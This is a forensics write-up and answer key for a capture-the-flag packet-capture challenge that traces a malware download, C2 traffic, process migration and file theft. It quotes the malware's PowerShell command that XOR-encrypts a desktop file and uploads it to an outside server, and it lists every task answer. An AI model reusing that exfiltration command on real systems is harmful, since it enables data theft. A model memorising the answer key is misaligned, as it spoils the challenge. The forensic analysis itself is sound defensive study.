# CincoDeTiburon :  RUNBOOK.md
# HTB Sherlock :  Network Forensics (PCAP) Lab

**Challenge:** CincoDeTiburon (Sherlock :  forensics)
**Evidence:** `CincoDeTiburon.pcapng` (84 MB, 78,102 packets)
**SHA256:** `471ea1db67da742457fa2f8fa5d50290bf5f3b927041033e270073d5eaf814c3`
**Victim host:** `10.0.0.34` (Windows 10, `DESKTOP-795CAQN`, user `Blue`)
**Status:** SOLVED :  all 11 tasks answered

---

## 1. Objective

Reconstruct a malware intrusion from a single packet capture: identify where a
malicious executable was downloaded, how it behaved (process creation, process
migration, C2), and how it exfiltrated a secret file :  then answer the 11
challenge questions with platform-acceptable values.

---

## 2. Evidence & Environment

- **Capture:** `CincoDeTiburon.pcapng` (pcapng, Ethernet, Dumpcap 5.0.0,
  Windows 10 build 19045, Intel PRO/1000 MT).
- **Working copy:** `/home/scop/.hermes/cache/scratch/htb-cincodetiburon/`
- **Source archive:** `/home/scop/Downloads/CincoDeTiburon.zip` (password `hacktheblue`)
- **Tooling:** `tshark`/`capinfos`, `python3` + `scapy`, standard shell utilities.
- **Key quirk:** the capture embeds a **custom pcapng block type `0x00000BAD` (decimal 2989; tshark shows it as "UNK2989")**
  (shown by tshark as "UNK2989") that carries **process telemetry** (name, image
  path, command line, user, PID, PPID, start time). This is the only place process
  facts live :  the C2 streams are TLS with no readable metadata.

### Sanity checks (run first)
```bash
capinfos CincoDeTiburon.pcapng | head -40
tshark -r CincoDeTiburon.pcapng -q -z endpoints,ip | head -60
```
Expected: dominant peers `10.0.0.34` (victim), `10.0.0.6` (C2), `209.94.62.96`
(download host / exfil server).

---

## 3. Investigation Phases

### Phase 1 :  Find the download
The victim fetched a Windows executable from a web server on port 1234.

```bash
tshark -r CincoDeTiburon.pcapng -Y 'http.request' -T fields \
  -e frame.time -e ip.dst -e tcp.dstport -e http.request.uri -e http.host
```
Look for `GET /download/RobRunAimBot.exe` with `Host: www.w3ch43t3rz.com:1234`.
Extract the 200 response body (the PE) and confirm the magic bytes:

```bash
# pull the response body from the relevant TCP stream, then:
file RobRunAimBot.exe      # PE32 executable (GUI) x86
sha256sum RobRunAimBot.exe
```
- Download URL: `http://www.w3ch43t3rz.com:1234/download/RobRunAimBot.exe`
- Server header: `Werkzeug/3.1.3`; `Content-Disposition: attachment; filename=RobRunAimBot.exe`
- Size: 7,680 bytes, valid MZ PE.

> **Task 1** :  the site is `www.w3ch43t3rz.com`. Note the spelling: it ends in
> `...t3rz` (z), **not** `...t3rs` (s).

### Phase 2 :  Identify the C2 and the process-creation telemetry
The malware beacons to an internal host on a TLS port. Separate the C2 from the
exfil endpoint (they are **different** IPs/ports).

- **C2:** `10.0.0.6:9876` (TLS; streams 37/38/154). Not the exfil target.
- **Exfil host:** `209.94.62.96:4321` (`/stash`).

Process facts are in the `0x00000BAD` (decimal 2989; tshark shows "UNK2989")
blocks. Walk the block list and parse the TLVs:

```python
# Each 0x00000BAD block body (16-byte header, 4 x uint32):
#   uint32 0x00007F6E  (PEN/signature)
#   uint32 3           (constant)
#   uint32 f2          (unrelated value :  NOT the PPID)
#   uint32 f3          = PID
#   then TLV options from offset 16 (uint16 type, uint16 len, value), each
#   4-byte padded:
#     opt2 = process name, opt3 = image path, opt4 = command line,
#     opt5 = PPID (uint32), opt7 = user, opt9 = start time (uint64 Unix nanoseconds)
```
> **Critical :  field mapping.** The **PID is the 4th uint32 (`f3`, offset 12)**;
> the **PPID is `opt5`**; the **start time is `opt9` interpreted as Unix
> nanoseconds** (not a FILETIME, and not `f2`). `f2` (e.g. 160) is unrelated.
> Two traps made earlier attempts wrong: (1) using `f2` as the PPID, and
> (2) **ignoring the 4-byte TLV padding** :  powershell's `opt2` length is 14
> (not a multiple of 4), so a parser that skips padding silently drops
> `opt4`/`opt5`/`opt9` for that block. Full parser: `proc_blocks.py` (handles
> padding) in the working directory.

Parse all blocks and print the process table:
```bash
python3 proc_blocks.py
```
Expected table (full, correct mapping with padding):

| Process | PID (`f3`) | PPID (`opt5`) | Start (UTC) |
|---|---|---|---|
| msedgewebview2.exe | 4152 | 5816 | 2026-12-07 01:39:20 |
| firefox.exe | 8368 | 8348 | 2026-12-07 01:39:34 |
| msedge.exe | 8976 | 8536 | 2026-12-07 01:39:35 |
| copilotapp.exe | 10280 | 9816 | 2026-12-07 01:39:37 |
| msedge.exe | 8536 | 4680 | 2026-12-07 01:39:35 |
| copilotapp.exe | 9816 | 4680 | 2026-12-07 01:39:37 |
| svchost.exe | 2292 | 672 | |
| svchost.exe | 2024 | 672 | |
| smartscreen.exe | 12236 | 816 | 2026-12-07 02:02:37 |
| **RobRunAimBot.exe** | **11164** | **8368** | **2026-12-07 02:02:40** |
| mDNSResponder.exe | 2180 | 672 | |
| svchost.exe | 3192 | 672 | |
| SearchApp.exe | 6804 | 816 | 2026-12-07 01:39:21 |
| explorer.exe | 4680 | 4612 | 2026-12-07 01:39:17 |
| powershell.exe | 4860 | 7868 | 2026-12-07 02:07:02 |

RobRunAimBot details: image + cmdline
`C:\Users\Blue\Downloads\RobRunAimBot.exe`, user
`DESKTOP-795CAQN\Blue`, `opt9` = `544124b954d6ee18` (→ Unix ns = 02:02:40 UTC).

> **Task 4** :  PID `11164`.
> **Task 5** :  start `2026-12-07 02:02:40` (process creation; NOT the 02:02:52
> C2 connect time).
> **Task 6** :  parent `firefox.exe:8368` (PPID `opt5`=8368 = firefox.exe PID).

### Phase 3 :  Migration (process injection / process hollowing)
The malware's network activity shifts from a high ephemeral port onto the port
used by the already-running `explorer.exe` (PID 4680, started 01:39:17). The
redirection coincides with a TCP port change (e.g. 50403 → 50515) at 02:06:19 : 
consistent with process injection/hollowing into the Explorer process.

- Migration: `explorer.exe:4680` (the activity was redirected into the running
  Explorer process at 02:06:19; that process started 01:39:17).

> **Task 7** :  `explorer.exe:4680`.

### Phase 4 :  The exfiltration (PowerShell)
A `powershell.exe` process (PID 4860, PPID 7868) starts at 02:07:02; its
`/stash` POST is on the wire at 02:07:15. The command line (from `opt4`) reads
the secret, XORs it with a repeating key, and POSTs it:

```
powershell -Command "[Text.Encoding]:ASCII.GetBytes('H3sN0tC0mingH0m3');
$d=[IO.File]:ReadAllBytes('C:\Users\Blue\Desktop\SECRET.txt');
for($i=0;$i -lt $d.Length;$i++){$d[$i]=$d[$i] -bxor $k[$i % $k.Length]};
(New-Object Net.WebClient).UploadData('http://209.94.62.96:4321/stash','POST',$d)"
```

Correlate with the wire: stream 165 = `POST /stash` to
`209.94.62.96:4321`, `Content-Length: 851`, server
`BaseHTTP/0.6 Python/3.13.5`, response body `ok`.

- **Task 8** :  `209.94.62.96:4321`
- **Task 9** :  `C:\Users\Blue\Desktop\SECRET.txt`
- **Task 10** :  `H3sN0tC0mingH0m3`

### Phase 5 :  Recover the secret
The 851-byte exfil body is encrypted with **repeating-key XOR** using the key
above (a single-byte XOR does *not* work :  verified). Decrypt and read the tail:

```bash
python3 - <<'EOF'
data = open("extracted/exfil_body.bin","rb").read()
key  = b"H3sN0tC0mingH0m3"
pt   = bytes(b ^ key[i % len(key)] for i, b in enumerate(data))
print(pt.decode(errors="replace"))
EOF
```
The plaintext is a "Personal Journal" diary; its final line is:

```
Anyway, the installer password is 'MomStillThinksImGood123'  better write it down...
```

> **Task 11** :  `MomStillThinksImGood123`

---

## 4. Answer Key (platform-acceptable)

| # | Question | Answer |
|---|---|---|
| 1 | Site the victim downloaded the file from | `www.w3ch43t3rz.com` |
| 2 | Malicious file name | `RobRunAimBot.exe` |
| 3 | IP the malicious file connected to (C2) | `10.0.0.6` |
| 4 | PID of the malicious process | `11164` |
| 5 | Process start time (UTC) | `2026-12-07 02:02:40` |
| 6 | Parent process and PPID | `firefox.exe:8368` |
| 7 | Migration target | `explorer.exe:4680` |
| 8 | Exfiltrated IP and port | `209.94.62.96:4321` |
| 9 | Full path of exfiltrated file | `C:\Users\Blue\Desktop\SECRET.txt` |
| 10 | Encryption key | `H3sN0tC0mingH0m3` |
| 11 | Secret in the exfiltrated document | `MomStillThinksImGood123` |

Note the two distinct endpoints: C2 = `10.0.0.6:9876` (Task 3); exfil =
`209.94.62.96:4321` (Task 8).

---

## 5. Troubleshooting / Gotchas

1. **Process block field mapping** :  PID=`f3` (4th uint32, offset 12),
   PPID=`opt5`, start=`opt9` (Unix ns); options are **4-byte padded**.
   Do **not** use `f2` as PPID (it is 160, unrelated) and do **not** read `opt9`
   as a FILETIME (it overflows to an impossible date).
2. **TLS carries no process metadata** :  C2 streams (38/154) are TLS; the
   process facts come only from `0x00000BAD` (decimal 2989) blocks.
3. **Two different IPs** :  C2 (`10.0.0.6`) vs exfil (`209.94.62.96`).
4. **Encryption is repeating-key XOR**, not single-byte :  a single-byte brute
   force fails; use the key from the PowerShell command line.
5. **Site spelling** :  `w3ch43t3rz.com` ends in `rz` (z), not `rs` (s).
6. **Start time** is process *creation* (02:02:40), not first C2 contact (02:02:52).

---

## 6. Appendix :  Artifacts

- Working dir: `/home/scop/.hermes/cache/scratch/htb-cincodetiburon/`
- `extracted/RobRunAimBot.exe` :  7,680 B PE (the malware; contains `10.0.0.6`,
  base64 payload blob, Firefox UA string).
- `extracted/exfil_body.bin` :  851 B encrypted exfil payload.
- `proc_blocks.py` :  parses all `0x00000BAD` (decimal 2989) blocks (correct
  field mapping + TLV padding).
- `frames.tsv` :  frame number / time / length for 78,102 frames (timing calib).
- `extract.py` :  stream reassembly / HTTP body extraction.

**Timeline (UTC, 2026-12-07):** download response ~02:02:39 → process start
02:02:40 → C2 connect 02:02:52 → migration 02:06:19 → `/stash` exfil 02:07:16.